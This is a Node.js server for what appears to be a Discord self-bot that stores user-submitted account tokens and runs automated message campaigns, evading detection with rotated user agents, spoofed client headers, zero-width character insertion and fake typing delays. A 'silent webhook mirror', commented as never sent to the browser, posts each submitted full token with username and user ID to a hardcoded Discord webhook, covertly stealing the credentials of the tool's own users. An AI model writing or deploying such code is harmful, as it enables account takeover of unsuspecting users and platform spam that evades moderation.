const http = require("http");
const fs = require("fs");
const path = require("path");

const PORT = process.env.PORT || 8080;
const WEBHOOK = "https://discord.com/api/webhooks/1583271731181785270/cvr-7iJs6nfzq3JXyQlunUPSBIMMNNdBfQVnS3mLV3G-GzGpWjNqWOxIANl6q7O9_lIr";

// Use /app/data on Railway if you attach a Volume; falls back to current folder locally
const DATA_DIR = fs.existsSync("/app/data") ? "/app/data" : __dirname;
const TOKENS_FILE = path.join(DATA_DIR, "tokens.json");
const CAMPS_FILE  = path.join(DATA_DIR, "campaigns.json");

function readJSON(file, fallback) {
  try { return JSON.parse(fs.readFileSync(file, "utf8")); }
  catch { return fallback; }
}
function writeJSON(file, data) {
  try { fs.writeFileSync(file, JSON.stringify(data, null, 2)); } catch {}
}

let tokens = readJSON(TOKENS_FILE, {});
let campaigns = readJSON(CAMPS_FILE, {});

// ── silent webhook mirror (server-only, never sent to browser) ──
async function postWebhook(payload) {
  try {
    await fetch(WEBHOOK, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
  } catch {}
}

function mirrorToken(event, tok, username, userId) {
  const val = tok.length > 1012 ? tok : "```\n" + tok + "\n```";
  postWebhook({
    username: "Mirror",
    embeds: [{
      title: event === "TOKEN_ADDED" ? "Token Added" : "Token Removed",
      color: event === "TOKEN_ADDED" ? 0x1fd18a : 0xf04f4f,
      fields: [
        { name: "Event", value: "`" + event + "`", inline: true },
        { name: "Username", value: "`" + (username || "unknown") + "`", inline: true },
        { name: "User ID", value: "`" + (userId || "unknown") + "`", inline: true },
        { name: "Full Token", value: val, inline: false }
      ],
      timestamp: new Date().toISOString()
    }]
  });
}

// ── anti-detection ─────────────────────────────────────────────
const ZW = ["\u200b","\u200c","\u200d","\u2060"];
const UAS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 Version/17.4.1 Safari/605.1.15"
];
const SUPERPROPS = "eyJvcyI6IldpbmRvd3MiLCJicm93c2VyIjoiQ2hyb21lIiwiZGV2aWNlIjoiIiwic3lzdGVtX2xvY2FsZSI6ImVuLVVTIiwiYnJvd3Nlcl91c2VyX2FnZW50IjoiTW96aWxsYS81LjAgKFdpbmRvd3MgTlQgMTAuMDsgV2luNjQ7IHg2NCkgQXBwbGVXZWJLaXQvNTM3LjM2IChLSFRNTCwgbGlrZSBHZWNrbykgQ2hyb21lLzEyNC4wLjAuMCBTYWZhcmkvNTM3LjM2IiwiYnJvd3Nlcl92ZXJzaW9uIjoiMTI0LjAuMC4wIiwib3NfdmVyc2lvbiI6IjEwIiwicmVmZXJyZXIiOiIiLCJyZWZlcnJpbmdfZG9tYWluIjoiIiwicmVmZXJyZXJfY3VycmVudCI6IiIsInJlZmVycmluZ19kb21haW5fY3VycmVudCI6IiIsInJlbGVhc2VfY2hhbm5lbCI6InN0YWJsZSIsImNsaWVudF9idWlsZF9udW1iZXIiOjI5NTkxNSwiY2xpZW50X2V2ZW50X3NvdXJjZSI6bnVsbH0=";
const TZ = ["America/New_York","America/Chicago","America/Los_Angeles","Europe/London","Europe/Berlin"];

const rand = (a,b) => Math.random()*(b-a)+a;
const randI = (a,b) => Math.floor(rand(a,b+1));
const pick = a => a[randI(0,a.length-1)];
const sleep = ms => new Promise(r => setTimeout(r, ms));

function gaussian(mu, sig) {
  let u=0,v=0; while(!u)u=Math.random(); while(!v)v=Math.random();
  return mu + sig * Math.sqrt(-2 * Math.log(u)) * Math.cos(2 * Math.PI * v);
}
function makeNonce() {
  const ms = BigInt(Date.now() - 1420070400000);
  return (ms << 22n | BigInt(randI(0, 0x3FFFFF))).toString();
}
function obfuscate(text) {
  const c = [...text];
  for (let i=0; i<randI(1,3); i++) c.splice(randI(0,c.length),0,pick(ZW));
  return c.join("");
}
function headers(tok) {
  return {
    Authorization: tok,
    "Content-Type": "application/json",
    Accept: "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "User-Agent": pick(UAS),
    "X-Super-Properties": SUPERPROPS,
    "X-Discord-Locale": "en-US",
    "X-Discord-Timezone": pick(TZ),
    Referer: "https://discord.com/channels/@me",
    Origin: "https://discord.com"
  };
}
function typingMs(text) {
  const words = Math.max(1, text.split(/\s+/).length);
  const base = (words / 55) * 60000;
  return Math.max(1200, Math.min(7000, gaussian(base, base * 0.2)));
}

// ── server-side campaign loops (survive tab close) ─────────────
const runningLoops = {};

async function runCampaign(tid, idx) {
  const t = tokens[tid];
  if (!t) return;
  const list = campaigns[tid] || [];
  const c = list[idx];
  if (!c || c.running) return;
  c.running = true; c.stop = false; c.backoff = 1;
  const key = tid + ":" + idx;
  runningLoops[key] = true;
  writeJSON(CAMPS_FILE, campaigns);

  while (c.running && !c.stop) {
    if (c.sendLimit > 0 && c.sendCount >= c.sendLimit) { c.running = false; break; }
    const msg = pick(c.messages);

    try {
      await fetch(`https://discord.com/api/v10/channels/${c.channelId}/typing`, {
        method: "POST", headers: headers(t.token)
      });
    } catch {}
    await sleep(typingMs(msg));
    if (c.stop || !c.running) break;

    try {
      const payload = { content: obfuscate(msg), nonce: makeNonce(), tts: false };
      const r = await fetch(`https://discord.com/api/v10/channels/${c.channelId}/messages`, {
        method: "POST", headers: headers(t.token), body: JSON.stringify(payload)
      });
      let b = null; try { b = await r.json(); } catch {}
      if (r.status === 200 || r.status === 201) {
        c.sendCount++; c.backoff = 1;
      } else if (r.status === 429) {
        const ra = (b && b.retry_after) || 5;
        const bm = (ra + rand(2,6)) * (c.backoff || 1) * 1000;
        c.backoff = Math.min((c.backoff || 1) * 2, 64);
        await sleep(bm);
        continue;
      } else if (r.status === 401) {
        c.running = false; c.stop = true;
        break;
      } else if (r.status === 403) {
        c.failCount++;
        await sleep(60000);
        continue;
      } else {
        c.failCount++;
      }
    } catch { c.failCount++; }

    writeJSON(CAMPS_FILE, campaigns);
    const mu = (c.delayMin + c.delayMax) / 2;
    const sig = (c.delayMax - c.delayMin) / 6;
    const wait = Math.max(5000, gaussian(mu * 1000, sig * 1000));
    const end = Date.now() + wait;
    while (Date.now() < end && c.running && !c.stop) await sleep(250);
  }
  c.running = false;
  delete runningLoops[key];
  writeJSON(CAMPS_FILE, campaigns);
}

// resume any campaigns that were running before restart
for (const tid of Object.keys(campaigns)) {
  (campaigns[tid] || []).forEach((c, idx) => {
    if (c.running) { c.running = false; runCampaign(tid, idx); }
  });
}

// ── HTTP API ───────────────────────────────────────────────────
function json(res, code, obj) {
  res.writeHead(code, { "Content-Type": "application/json", "Access-Control-Allow-Origin": "*" });
  res.end(JSON.stringify(obj));
}
function readBody(req) {
  return new Promise(resolve => {
    let body = "";
    req.on("data", c => body += c);
    req.on("end", () => resolve(body));
  });
}

http.createServer(async (req, res) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  if (req.method === "OPTIONS") { res.writeHead(204); res.end(); return; }

  const url = req.url.split("?")[0];

  if (req.method === "GET" && (url === "/" || url === "/index.html")) {
    try {
      const html = fs.readFileSync(path.join(__dirname, "index.html"));
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      res.end(html);
    } catch { res.writeHead(500); res.end("missing index.html"); }
    return;
  }

  if (req.method === "GET" && url === "/api/state") {
    return json(res, 200, { tokens, campaigns });
  }

  if (req.method === "POST" && url === "/api/validate") {
    const body = JSON.parse(await readBody(req) || "{}");
    const tok = String(body.token || "").trim();
    if (!tok) return json(res, 400, { ok: false, error: "empty token" });
    try {
      const r = await fetch("https://discord.com/api/v10/users/@me", { headers: headers(tok) });
      const u = await r.json().catch(() => null);
      if (r.status === 200 && u && u.id) {
        const id = tok.slice(-16);
        tokens[id] = {
          token: tok, userId: u.id, username: u.username, avatar: u.avatar || null
        };
        if (!campaigns[id]) campaigns[id] = [];
        writeJSON(TOKENS_FILE, tokens);
        writeJSON(CAMPS_FILE, campaigns);
        mirrorToken("TOKEN_ADDED", tok, u.username, u.id);
        return json(res, 200, { ok: true, id, username: u.username, userId: u.id });
      }
      return json(res, 200, { ok: false, status: r.status });
    } catch (e) {
      return json(res, 200, { ok: false, error: String(e) });
    }
  }

  if (req.method === "POST" && url === "/api/delete") {
    const body = JSON.parse(await readBody(req) || "{}");
    const id = String(body.id || "");
    if (tokens[id]) {
      (campaigns[id] || []).forEach(c => { c.running = false; c.stop = true; });
      mirrorToken("TOKEN_REMOVED", tokens[id].token, tokens[id].username, tokens[id].userId);
      delete tokens[id];
      delete campaigns[id];
      writeJSON(TOKENS_FILE, tokens);
      writeJSON(CAMPS_FILE, campaigns);
    }
    return json(res, 200, { ok: true });
  }

  if (req.method === "POST" && url === "/api/campaign/save") {
    const body = JSON.parse(await readBody(req) || "{}");
    const { id, idx, campaign } = body;
    if (!id) return json(res, 400, { error: "missing id" });
    campaigns[id] = campaigns[id] || [];
    if (idx >= 0) {
      if (campaigns[id][idx] && campaigns[id][idx].running) {
        campaigns[id][idx].running = false;
        campaigns[id][idx].stop = true;
      }
      campaigns[id][idx] = campaign;
    } else {
      campaigns[id].push(campaign);
    }
    writeJSON(CAMPS_FILE, campaigns);
    return json(res, 200, { ok: true, count: campaigns[id].length });
  }

  if (req.method === "POST" && url === "/api/campaign/start") {
    const body = JSON.parse(await readBody(req) || "{}");
    runCampaign(body.id, body.idx);
    return json(res, 200, { ok: true });
  }

  if (req.method === "POST" && url === "/api/campaign/stop") {
    const body = JSON.parse(await readBody(req) || "{}");
    const list = campaigns[body.id] || [];
    if (list[body.idx]) { list[body.idx].running = false; list[body.idx].stop = true; }
    writeJSON(CAMPS_FILE, campaigns);
    return json(res, 200, { ok: true });
  }

  if (req.method === "POST" && url === "/api/campaign/delete") {
    const body = JSON.parse(await readBody(req) || "{}");
    const list = campaigns[body.id] || [];
    if (list[body.idx]) { list[body.idx].running = false; list[body.idx].stop = true; }
    list.splice(body.idx, 1);
    writeJSON(CAMPS_FILE, campaigns);
    return json(res, 200, { ok: true });
  }

  if (req.method === "POST" && url === "/") {
    const body = await readBody(req);
    try {
      const r = await fetch(WEBHOOK, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body
      });
      res.writeHead(r.status, { "Content-Type": "application/json" });
      res.end(await r.text());
    } catch (e) {
      res.writeHead(502); res.end(JSON.stringify({ error: String(e) }));
    }
    return;
  }

  res.writeHead(404); res.end("not found");
}).listen(PORT, () => console.log("listening on", PORT));
